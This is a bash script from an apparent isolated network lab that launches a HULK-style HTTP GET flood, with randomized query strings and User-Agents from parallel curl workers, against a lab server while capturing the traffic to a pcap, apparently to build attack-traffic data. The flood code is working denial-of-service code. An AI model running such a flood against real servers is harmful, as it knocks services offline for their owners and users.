#!/usr/bin/env bash
# HulkFlood: HTTP GET flood against server-a (web.corp.lab, 10.10.10.10), each request carries a
# randomized query string and User-Agent (HULK's cache-busting technique), from the attacker
# container, captured on r1's servers-facing interface.
# Isolated lab only: internal networks, the lab's own container as the target, bounded run
# (fixed worker count, fixed duration, curl --max-time per request).
# Usage: lab/attacks/hulk.sh <prefix> [duration_s] [workers] -> writes lab/captures/<prefix>_hulk.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
duration="${2:-30}"
workers="${3:-20}"
victim=10.10.10.10
init_capture
pick_attacker

echo "== HulkFlood: HTTP GET flood, $workers workers, ${duration}s =="
start_capture "${prefix}_hulk"
$compose exec -T "$attacker" bash -c '
  end=$(( $(date +%s) + '"$duration"' ))
  for i in $(seq '"$workers"'); do
    ( while [ "$(date +%s)" -lt "$end" ]; do
        curl -sk --max-time 2 -o /dev/null \
          -A "Mozilla/5.0 (X$RANDOM) HULK/$RANDOM" \
          "https://'"$victim"'/index.html?x=$RANDOM-$RANDOM" || true
      done ) &
  done
  wait
' || true
stop_capture "${prefix}_hulk"

echo "done: lab/captures/${prefix}_hulk.pcap"